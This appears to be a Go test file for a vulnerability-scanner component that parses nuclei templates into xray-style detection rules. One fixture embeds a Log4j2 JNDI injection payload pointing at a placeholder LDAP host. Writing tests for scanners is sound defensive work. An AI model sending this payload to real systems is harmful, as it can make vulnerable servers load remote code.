package poc

import (
	"strings"
	"testing"
)

// nuclei 模板必须能直接被 Parse 吃掉（不需要先跑 pocimport 做格式转换）。
// 这是"吃语料"能力的核心：nuclei 上万个社区模板，不能加载就等于永远落后一版。
func TestParseNucleiWordMatcher(t *testing.T) {
	src := `
id: CVE-2021-44228
info:
  name: Log4j2 RCE
  author: test
  severity: critical
  tags: cve,rce,log4j
http:
  - method: GET
    path:
      - "{{BaseURL}}/?x=${jndi:ldap://x.test/a}"
    matchers-condition: and
    matchers:
      - type: word
        words: ["Error", "Exception"]
        condition: or
      - type: status
        status: [200, 500]
`
	p, err := Parse([]byte(src), "test.yaml")
	if err != nil {
		t.Fatalf("Parse: %v", err)
	}
	if p.Severity != SeverityCritical {
		t.Fatalf("severity = %s, want critical", p.Severity)
	}
	if len(p.Rules) != 1 {
		t.Fatalf("规则数 = %d, want 1", len(p.Rules))
	}
	r := p.Rules[0]
	if strings.HasPrefix(r.Request.Path, "http") {
		t.Fatalf("{{BaseURL}} 没有被剥掉，path 成了绝对 URL: %q", r.Request.Path)
	}
	if !strings.Contains(r.Expression, "&&") {
		t.Fatalf("matchers-condition: and 应产生 && 连接，实际: %s", r.Expression)
	}
	if !strings.Contains(r.Expression, "bcontains") || !strings.Contains(r.Expression, "response.status") {
		t.Fatalf("表达式没覆盖 word 与 status 两种 matcher: %s", r.Expression)
	}
	if p.Expression != "n00()" {
		t.Fatalf("顶层表达式 = %q", p.Expression)
	}
}

// dsl matcher 里的常见函数要映射成活表达式。
// 映射不出来的必须**整条跳过**——半吊子的转换会造出"看着像命中其实判错"的规则。
func TestParseNucleiDSLMatcher(t *testing.T) {
	src := `
id: dsl-test
info:
  name: dsl
  severity: high
http:
  - method: POST
    path: ["/api"]
    body: '{"a":1}'
    headers:
      Content-Type: application/json
    matchers:
      - type: dsl
        dsl:
          - "status_code == 200 && contains(body, 'success')"
          - "len(body) > 100"
`
	p, err := Parse([]byte(src), "dsl.yaml")
	if err != nil {
		t.Fatalf("Parse: %v", err)
	}
	expr := p.Rules[0].Expression
	if !strings.Contains(expr, "response.status == 200") {
		t.Fatalf("status_code 未映射: %s", expr)
	}
	if !strings.Contains(expr, `bcontains(b"success")`) {
		t.Fatalf("contains(body,...) 未映射: %s", expr)
	}
	if !strings.Contains(expr, "len(response.body) > 100") {
		t.Fatalf("len(body) 未映射: %s", expr)
	}
}

// 表达不出来的 matcher 必须让整条规则失效，而不是退化成"请求成功即命中"。
func TestParseNucleiSkipsUnsupportedMatcher(t *testing.T) {
	src := `
id: unsupported
info:
  name: x
  severity: low
http:
  - method: GET
    path: ["/"]
    matchers:
      - type: word
        words: ["ok"]
      - type: xpath
        xpath: ["//div"]
`
	if _, err := Parse([]byte(src), "un.yaml"); err == nil {
		t.Fatal("含无法转换的 matcher 时应报错跳过，而不是生成空规则")
	}
}

// raw 请求模式：nuclei 的 raw 是完整 HTTP 报文，要原样带过去。
func TestParseNucleiRawRequest(t *testing.T) {
	src := `
id: raw-test
info:
  name: raw
  severity: medium
http:
  - raw:
      - |
        GET /admin HTTP/1.1
        Host: {{BaseURL}}
    matchers:
      - type: status
        status: [200]
`
	p, err := Parse([]byte(src), "raw.yaml")
	if err != nil {
		t.Fatalf("Parse: %v", err)
	}
	if !strings.Contains(p.Rules[0].Request.Raw, "GET /admin") {
		t.Fatalf("raw 未保留: %q", p.Rules[0].Request.Raw)
	}
}

// xray 模板不能被误判成 nuclei（两者都有 id/info）。
func TestXrayTemplateNotTreatedAsNuclei(t *testing.T) {
	src := `
id: xray-demo
info:
  name: demo
  severity: high
rules:
  r0:
    request:
      method: GET
      path: /
    expression: response.status == 200
expression: r0()
`
	p, err := Parse([]byte(src), "x.yaml")
	if err != nil {
		t.Fatalf("Parse: %v", err)
	}
	if len(p.Rules) != 1 || p.Rules[0].Key != "r0" {
		t.Fatalf("xray 模板解析走错了路径: %+v", p.Rules)
	}
}

// 布尔切分只在最外层生效：字符串里的 " && " 不能被当逻辑运算符切掉。
func TestSplitBoolExprRespectsString(t *testing.T) {
	parts, ops, ok := splitBoolExpr("contains(body, 'a && b') && status_code == 200")
	if !ok {
		t.Fatal("应能切分")
	}
	if len(parts) != 2 || len(ops) != 1 || ops[0] != "&&" {
		t.Fatalf("切分结果错: parts=%v ops=%v", parts, ops)
	}
	if !strings.Contains(parts[0], "a && b") {
		t.Fatalf("字符串内的 && 被误切: %q", parts[0])
	}
}
